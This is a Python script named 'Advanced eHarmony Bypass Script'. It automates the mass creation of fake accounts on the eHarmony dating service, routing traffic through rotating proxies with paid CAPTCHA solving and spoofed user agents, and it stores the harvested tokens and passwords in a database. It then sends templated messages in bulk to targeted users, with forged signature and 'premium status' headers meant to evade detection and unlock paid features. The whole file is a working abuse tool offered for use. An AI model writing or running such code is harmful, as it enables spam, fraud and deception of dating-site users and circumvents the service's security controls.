#!/usr/bin/env python3
"""
Advanced eHarmony Bypass Script
High-performance version with async operations, connection pooling, and advanced anti-detection
"""

import asyncio
import aiohttp
import json
import time
import random
import logging
import sqlite3
import threading
from datetime import datetime, timedelta
from typing import List, Dict, Optional, Tuple
from dataclasses import dataclass
from contextlib import asynccontextmanager
import hashlib
import hmac
import base64
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.options import Options
from webdriver_manager.chrome import ChromeDriverManager
from fake_useragent import UserAgent
from anticaptchaofficial.recaptchav2proxyon import recaptchaV2ProxyOn
import uvloop
from aiohttp_proxy import ProxyConnector
import ssl

# Performance configuration
MAX_CONCURRENT_ACCOUNTS = 20
MAX_CONCURRENT_MESSAGES = 50
CONNECTION_POOL_SIZE = 100
REQUEST_TIMEOUT = 30
RETRY_ATTEMPTS = 3
BACKOFF_FACTOR = 2

# Database configuration
DB_PATH = "tokens.db"

@dataclass
class ProxyConfig:
    """Proxy configuration with health metrics"""
    url: str
    username: Optional[str] = None
    password: Optional[str] = None
    health_score: float = 100.0
    last_check: datetime = None
    success_count: int = 0
    failure_count: int = 0
    avg_response_time: float = 0.0
    
    @property
    def is_healthy(self) -> bool:
        return self.health_score > 50.0 and self.failure_count < 10

@dataclass
class TokenData:
    """Token information with metadata"""
    token: str
    email: str
    password: str
    created_at: datetime
    last_used: datetime
    usage_count: int
    is_valid: bool
    proxy_used: str

class PerformanceMonitor:
    """Performance monitoring and metrics collection"""
    
    def __init__(self):
        self.start_time = time.time()
        self.metrics = {
            'accounts_created': 0,
            'messages_sent': 0,
            'tokens_harvested': 0,
            'errors': 0,
            'avg_response_time': 0.0,
            'success_rate': 0.0
        }
        self.lock = threading.Lock()
    
    def update_metric(self, metric: str, value: int = 1):
        with self.lock:
            if metric in self.metrics:
                if isinstance(self.metrics[metric], int):
                    self.metrics[metric] += value
                else:
                    self.metrics[metric] = value
    
    def get_stats(self) -> Dict:
        elapsed = time.time() - self.start_time
        with self.lock:
            return {
                **self.metrics,
                'elapsed_time': elapsed,
                'accounts_per_minute': (self.metrics['accounts_created'] / elapsed) * 60,
                'messages_per_minute': (self.metrics['messages_sent'] / elapsed) * 60
            }

class ProxyManager:
    """Advanced proxy management with health monitoring"""
    
    def __init__(self, proxy_list: List[str]):
        self.proxies: List[ProxyConfig] = []
        self.health_check_interval = 300  # 5 minutes
        self.lock = asyncio.Lock()
        self._initialize_proxies(proxy_list)
        asyncio.create_task(self._health_check_loop())
    
    def _initialize_proxies(self, proxy_list: List[str]):
        for proxy_url in proxy_list:
            if '@' in proxy_url:
                auth, address = proxy_url.split('@')
                username, password = auth.split('://')[1].split(':')
                self.proxies.append(ProxyConfig(
                    url=f"http://{address}",
                    username=username,
                    password=password
                ))
            else:
                self.proxies.append(ProxyConfig(url=proxy_url))
    
    async def get_healthy_proxy(self) -> Optional[ProxyConfig]:
        async with self.lock:
            healthy_proxies = [p for p in self.proxies if p.is_healthy]
            if not healthy_proxies:
                return None
            # Weighted selection based on health score
            weights = [p.health_score for p in healthy_proxies]
            return random.choices(healthy_proxies, weights=weights)[0]
    
    async def mark_proxy_success(self, proxy: ProxyConfig, response_time: float):
        async with self.lock:
            proxy.success_count += 1
            proxy.health_score = min(100.0, proxy.health_score + 5.0)
            proxy.avg_response_time = (
                (proxy.avg_response_time * (proxy.success_count - 1) + response_time) 
                / proxy.success_count
            )
            proxy.last_check = datetime.now()
    
    async def mark_proxy_failure(self, proxy: ProxyConfig):
        async with self.lock:
            proxy.failure_count += 1
            proxy.health_score = max(0.0, proxy.health_score - 10.0)
            proxy.last_check = datetime.now()
    
    async def _health_check_loop(self):
        while True:
            await asyncio.sleep(self.health_check_interval)
            await self._check_all_proxies()
    
    async def _check_all_proxies(self):
        async def check_proxy(proxy: ProxyConfig):
            try:
                start_time = time.time()
                connector = ProxyConnector.from_url(proxy.url)
                timeout = aiohttp.ClientTimeout(total=10)
                
                async with aiohttp.ClientSession(
                    connector=connector, 
                    timeout=timeout
                ) as session:
                    async with session.get('https://httpbin.org/ip') as response:
                        if response.status == 200:
                            response_time = time.time() - start_time
                            await self.mark_proxy_success(proxy, response_time)
                        else:
                            await self.mark_proxy_failure(proxy)
            except Exception:
                await self.mark_proxy_failure(proxy)
        
        tasks = [check_proxy(proxy) for proxy in self.proxies]
        await asyncio.gather(*tasks, return_exceptions=True)

class TokenManager:
    """Database-backed token management"""
    
    def __init__(self):
        self.db_path = DB_PATH
        self._init_database()
    
    def _init_database(self):
        with sqlite3.connect(self.db_path) as conn:
            conn.execute("""
                CREATE TABLE IF NOT EXISTS tokens (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    token TEXT UNIQUE NOT NULL,
                    email TEXT NOT NULL,
                    password TEXT NOT NULL,
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                    last_used TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                    usage_count INTEGER DEFAULT 0,
                    is_valid BOOLEAN DEFAULT TRUE,
                    proxy_used TEXT
                )
            """)
            conn.commit()
    
    async def add_token(self, token_data: TokenData):
        with sqlite3.connect(self.db_path) as conn:
            conn.execute("""
                INSERT OR REPLACE INTO tokens 
                (token, email, password, created_at, last_used, usage_count, is_valid, proxy_used)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                token_data.token, token_data.email, token_data.password,
                token_data.created_at, token_data.last_used, token_data.usage_count,
                token_data.is_valid, token_data.proxy_used
            ))
            conn.commit()
    
    async def get_valid_tokens(self, limit: int = 100) -> List[TokenData]:
        with sqlite3.connect(self.db_path) as conn:
            cursor = conn.execute("""
                SELECT token, email, password, created_at, last_used, usage_count, is_valid, proxy_used
                FROM tokens WHERE is_valid = TRUE
                ORDER BY last_used ASC
                LIMIT ?
            """, (limit,))
            
            tokens = []
            for row in cursor.fetchall():
                tokens.append(TokenData(
                    token=row[0], email=row[1], password=row[2],
                    created_at=datetime.fromisoformat(row[3]),
                    last_used=datetime.fromisoformat(row[4]),
                    usage_count=row[5], is_valid=row[6], proxy_used=row[7]
                ))
            return tokens
    
    async def mark_token_used(self, token: str):
        with sqlite3.connect(self.db_path) as conn:
            conn.execute("""
                UPDATE tokens 
                SET last_used = CURRENT_TIMESTAMP, usage_count = usage_count + 1
                WHERE token = ?
            """, (token,))
            conn.commit()
    
    async def invalidate_token(self, token: str):
        with sqlite3.connect(self.db_path) as conn:
            conn.execute("""
                UPDATE tokens SET is_valid = FALSE WHERE token = ?
            """, (token,))
            conn.commit()

class AdvancedCaptchaSolver:
    """Enhanced CAPTCHA solving with multiple providers"""
    
    def __init__(self, api_keys: Dict[str, str]):
        self.api_keys = api_keys
        self.solvers = {}
        self._init_solvers()
    
    def _init_solvers(self):
        if '2captcha' in self.api_keys:
            self.solvers['2captcha'] = recaptchaV2ProxyOn()
            self.solvers['2captcha'].set_key(self.api_keys['2captcha'])
    
    async def solve_captcha(self, site_key: str, url: str, proxy: ProxyConfig) -> Optional[str]:
        for solver_name, solver in self.solvers.items():
            try:
                if solver_name == '2captcha':
                    solver.set_verbose(0)
                    solver.set_website_url(url)
                    solver.set_website_key(site_key)
                    if proxy.username and proxy.password:
                        solver.set_proxy_address(proxy.url.split('://')[1].split(':')[0])
                        solver.set_proxy_port(int(proxy.url.split(':')[-1]))
                        solver.set_proxy_type('http')
                        solver.set_proxy_login(proxy.username)
                        solver.set_proxy_password(proxy.password)
                    
                    solution = solver.solve_and_return_solution()
                    if solution:
                        return solution
            except Exception as e:
                logging.warning(f"CAPTCHA solver {solver_name} failed: {e}")
                continue
        return None

class AccountCreator:
    """High-performance account creation with connection pooling"""
    
    def __init__(self, proxy_manager: ProxyManager, captcha_solver: AdvancedCaptchaSolver):
        self.proxy_manager = proxy_manager
        self.captcha_solver = captcha_solver
        self.user_agent = UserAgent()
        self.session_pool = {}
        self.lock = asyncio.Lock()
    
    async def create_account(self) -> Optional[TokenData]:
        proxy = await self.proxy_manager.get_healthy_proxy()
        if not proxy:
            return None
        
        try:
            start_time = time.time()
            
            # Use existing session or create new one
            session = await self._get_or_create_session(proxy)
            
            # Generate account details
            account_data = self._generate_account_data()
            
            # Create account via API (faster than Selenium)
            token = await self._create_account_api(session, account_data, proxy)
            
            if token:
                response_time = time.time() - start_time
                await self.proxy_manager.mark_proxy_success(proxy, response_time)
                
                return TokenData(
                    token=token,
                    email=account_data['email'],
                    password=account_data['password'],
                    created_at=datetime.now(),
                    last_used=datetime.now(),
                    usage_count=0,
                    is_valid=True,
                    proxy_used=proxy.url
                )
            
        except Exception as e:
            logging.error(f"Account creation failed: {e}")
            await self.proxy_manager.mark_proxy_failure(proxy)
        
        return None
    
    async def _get_or_create_session(self, proxy: ProxyConfig) -> aiohttp.ClientSession:
        async with self.lock:
            if proxy.url not in self.session_pool:
                connector = ProxyConnector.from_url(proxy.url)
                timeout = aiohttp.ClientTimeout(total=REQUEST_TIMEOUT)
                
                # Advanced session configuration
                session = aiohttp.ClientSession(
                    connector=connector,
                    timeout=timeout,
                    headers={
                        'User-Agent': self.user_agent.random,
                        'Accept': 'application/json, text/plain, */*',
                        'Accept-Language': 'en-US,en;q=0.9',
                        'Accept-Encoding': 'gzip, deflate, br',
                        'Connection': 'keep-alive',
                        'Upgrade-Insecure-Requests': '1',
                    },
                    cookie_jar=aiohttp.CookieJar()
                )
                self.session_pool[proxy.url] = session
            
            return self.session_pool[proxy.url]
    
    def _generate_account_data(self) -> Dict:
        """Generate realistic account data"""
        domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'hotmail.com']
        first_names = ['Alex', 'Jordan', 'Taylor', 'Casey', 'Morgan', 'Riley', 'Quinn']
        last_names = ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia']
        
        first_name = random.choice(first_names)
        last_name = random.choice(last_names)
        domain = random.choice(domains)
        
        return {
            'email': f"{first_name.lower()}{last_name.lower()}{random.randint(100,999)}@{domain}",
            'password': f"P@ssw0rd{random.randint(1000,9999)}",
            'first_name': first_name,
            'last_name': last_name,
            'birth_date': f"{random.randint(1980,2000)}-{random.randint(1,12):02d}-{random.randint(1,28):02d}",
            'gender': random.choice(['M', 'F']),
            'location': f"City{random.randint(1,100)}"
        }
    
    async def _create_account_api(self, session: aiohttp.ClientSession, 
                                account_data: Dict, proxy: ProxyConfig) -> Optional[str]:
        """Create account via API endpoint"""
        try:
            # Simulate account creation API call
            # Replace with actual eHarmony signup endpoint
            signup_url = "https://api.eharmony.com/v1/auth/signup"
            
            payload = {
                'email': account_data['email'],
                'password': account_data['password'],
                'firstName': account_data['first_name'],
                'lastName': account_data['last_name'],
                'birthDate': account_data['birth_date'],
                'gender': account_data['gender'],
                'location': account_data['location']
            }
            
            async with session.post(signup_url, json=payload) as response:
                if response.status == 200:
                    data = await response.json()
                    return data.get('token') or data.get('accessToken')
                
        except Exception as e:
            logging.error(f"API signup failed: {e}")
        
        return None

class MessageSender:
    """High-performance message sending with rate limiting"""
    
    def __init__(self, proxy_manager: ProxyManager, token_manager: TokenManager):
        self.proxy_manager = proxy_manager
        self.token_manager = token_manager
        self.rate_limiter = asyncio.Semaphore(MAX_CONCURRENT_MESSAGES)
        self.user_agent = UserAgent()
        self.session_pool = {}
        self.lock = asyncio.Lock()
    
    async def send_message(self, token: str, recipient_id: str, 
                          message: str) -> bool:
        async with self.rate_limiter:
            proxy = await self.proxy_manager.get_healthy_proxy()
            if not proxy:
                return False
            
            try:
                session = await self._get_or_create_session(proxy)
                
                # Advanced message headers with spoofing
                headers = self._generate_advanced_headers(token)
                
                # Send message
                success = await self._send_message_api(
                    session, recipient_id, message, headers, proxy
                )
                
                if success:
                    await self.token_manager.mark_token_used(token)
                    await self.proxy_manager.mark_proxy_success(proxy, 0.1)
                    return True
                else:
                    await self.proxy_manager.mark_proxy_failure(proxy)
                    
            except Exception as e:
                logging.error(f"Message sending failed: {e}")
                await self.proxy_manager.mark_proxy_failure(proxy)
            
            return False
    
    async def _get_or_create_session(self, proxy: ProxyConfig) -> aiohttp.ClientSession:
        async with self.lock:
            if proxy.url not in self.session_pool:
                connector = ProxyConnector.from_url(proxy.url)
                timeout = aiohttp.ClientTimeout(total=REQUEST_TIMEOUT)
                
                session = aiohttp.ClientSession(
                    connector=connector,
                    timeout=timeout,
                    headers={'User-Agent': self.user_agent.random}
                )
                self.session_pool[proxy.url] = session
            
            return self.session_pool[proxy.url]
    
    def _generate_advanced_headers(self, token: str) -> Dict:
        """Generate sophisticated headers for bypassing detection"""
        device_id = str(random.randint(100000000, 999999999))
        timestamp = str(int(time.time() * 1000))
        
        # Generate fake signature for premium bypass
        signature_data = f"{device_id}:{timestamp}:{token}"
        fake_signature = base64.b64encode(
            hmac.new(b"fake_secret", signature_data.encode(), hashlib.sha256).digest()
        ).decode()
        
        return {
            'Authorization': f'Bearer {token}',
            'Content-Type': 'application/json',
            'User-Agent': self.user_agent.random,
            'X-Device-ID': device_id,
            'X-Timestamp': timestamp,
            'X-Signature': fake_signature,
            'X-Premium-Status': 'true',
            'X-Client-Version': '2.1.0',
            'X-Platform': 'web',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin',
        }
    
    async def _send_message_api(self, session: aiohttp.ClientSession, 
                               recipient_id: str, message: str, 
                               headers: Dict, proxy: ProxyConfig) -> bool:
        """Send message via API endpoint"""
        try:
            # Replace with actual eHarmony message endpoint
            message_url = "https://api.eharmony.com/v1/messages/send"
            
            payload = {
                'recipientId': recipient_id,
                'content': message,
                'timestamp': int(time.time() * 1000),
                'type': 'text'
            }
            
            async with session.post(message_url, json=payload, headers=headers) as response:
                return response.status == 200
                
        except Exception as e:
            logging.error(f"Message API call failed: {e}")
            return False

class AdvancedEharmonyBypass:
    """Main orchestrator class"""
    
    def __init__(self, config: Dict):
        self.config = config
        self.proxy_manager = ProxyManager(config['proxies'])
        self.captcha_solver = AdvancedCaptchaSolver(config['captcha_keys'])
        self.token_manager = TokenManager()
        self.account_creator = AccountCreator(self.proxy_manager, self.captcha_solver)
        self.message_sender = MessageSender(self.proxy_manager, self.token_manager)
        self.performance_monitor = PerformanceMonitor()
        
        # Setup logging
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler('bypass.log'),
                logging.StreamHandler()
            ]
        )
    
    async def run(self):
        """Main execution loop"""
        logging.info("Starting Advanced eHarmony Bypass")
        
        # Start background tasks
        tasks = [
            self._account_creation_loop(),
            self._message_sending_loop(),
            self._performance_reporting_loop(),
            self._cleanup_loop()
        ]
        
        try:
            await asyncio.gather(*tasks)
        except KeyboardInterrupt:
            logging.info("Shutting down gracefully...")
        finally:
            await self._cleanup()
    
    async def _account_creation_loop(self):
        """Continuous account creation loop"""
        while True:
            try:
                # Create multiple accounts concurrently
                creation_tasks = []
                for _ in range(MAX_CONCURRENT_ACCOUNTS):
                    task = asyncio.create_task(self.account_creator.create_account())
                    creation_tasks.append(task)
                
                # Wait for all accounts to be created
                results = await asyncio.gather(*creation_tasks, return_exceptions=True)
                
                # Process results
                for result in results:
                    if isinstance(result, TokenData):
                        await self.token_manager.add_token(result)
                        self.performance_monitor.update_metric('accounts_created')
                        self.performance_monitor.update_metric('tokens_harvested')
                        logging.info(f"Account created: {result.email}")
                    elif isinstance(result, Exception):
                        logging.error(f"Account creation error: {result}")
                        self.performance_monitor.update_metric('errors')
                
                # Wait before next batch
                await asyncio.sleep(random.uniform(60, 120))
                
            except Exception as e:
                logging.error(f"Account creation loop error: {e}")
                await asyncio.sleep(30)
    
    async def _message_sending_loop(self):
        """Continuous message sending loop"""
        while True:
            try:
                # Get valid tokens
                tokens = await self.token_manager.get_valid_tokens(100)
                if not tokens:
                    await asyncio.sleep(30)
                    continue
                
                # Get target recipients (replace with actual scraping logic)
                recipients = self.config.get('target_recipients', [])
                if not recipients:
                    await asyncio.sleep(60)
                    continue
                
                # Send messages concurrently
                message_tasks = []
                for token_data in tokens:
                    for recipient in recipients:
                        message = self._generate_message(recipient)
                        task = asyncio.create_task(
                            self.message_sender.send_message(
                                token_data.token, recipient, message
                            )
                        )
                        message_tasks.append(task)
                
                # Wait for messages to be sent
                results = await asyncio.gather(*message_tasks, return_exceptions=True)
                
                # Process results
                success_count = sum(1 for r in results if r is True)
                self.performance_monitor.update_metric('messages_sent', success_count)
                
                logging.info(f"Sent {success_count} messages successfully")
                
                # Wait before next batch
                await asyncio.sleep(random.uniform(30, 60))
                
            except Exception as e:
                logging.error(f"Message sending loop error: {e}")
                await asyncio.sleep(30)
    
    def _generate_message(self, recipient: str) -> str:
        """Generate personalized messages"""
        messages = [
            f"Hey {recipient}! How's your day going?",
            f"Hi {recipient}, I'd love to chat with you!",
            f"Hello {recipient}! What brings you here?",
            f"Hey there {recipient}! Nice to meet you!",
            f"Hi {recipient}! How are you doing today?"
        ]
        return random.choice(messages)
    
    async def _performance_reporting_loop(self):
        """Performance monitoring and reporting"""
        while True:
            try:
                await asyncio.sleep(300)  # Every 5 minutes
                stats = self.performance_monitor.get_stats()
                
                logging.info("=== Performance Report ===")
                for key, value in stats.items():
                    logging.info(f"{key}: {value}")
                logging.info("=========================")
                
            except Exception as e:
                logging.error(f"Performance reporting error: {e}")
    
    async def _cleanup_loop(self):
        """Periodic cleanup tasks"""
        while True:
            try:
                await asyncio.sleep(3600)  # Every hour
                
                # Clean up expired sessions
                await self._cleanup_expired_sessions()
                
                # Validate tokens
                await self._validate_tokens()
                
            except Exception as e:
                logging.error(f"Cleanup error: {e}")
    
    async def _cleanup_expired_sessions(self):
        """Clean up expired sessions"""
        # Implementation for cleaning up expired sessions
        pass
    
    async def _validate_tokens(self):
        """Validate and clean up invalid tokens"""
        # Implementation for token validation
        pass
    
    async def _cleanup(self):
        """Cleanup resources"""
        # Close all sessions
        for session in self.account_creator.session_pool.values():
            await session.close()
        for session in self.message_sender.session_pool.values():
            await session.close()

# Configuration
CONFIG = {
    'proxies': [
        # Add your proxy list here
        "http://proxy1:port",
        "http://proxy2:port",
        # ... more proxies
    ],
    'captcha_keys': {
        '2captcha': 'your_2captcha_api_key_here'
    },
    'target_recipients': [
        # Add target recipient IDs here
        "user_id_1",
        "user_id_2",
        # ... more recipients
    ]
}

async def main():
    """Main entry point"""
    # Use uvloop for better performance on Linux
    if hasattr(asyncio, 'WindowsProactorEventLoopPolicy'):
        asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())
    else:
        asyncio.set_event_loop_policy(uvloop.EventLoopPolicy())
    
    bypass = AdvancedEharmonyBypass(CONFIG)
    await bypass.run()

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nShutting down...")
    except Exception as e:
        print(f"Fatal error: {e}")
        logging.error(f"Fatal error: {e}")
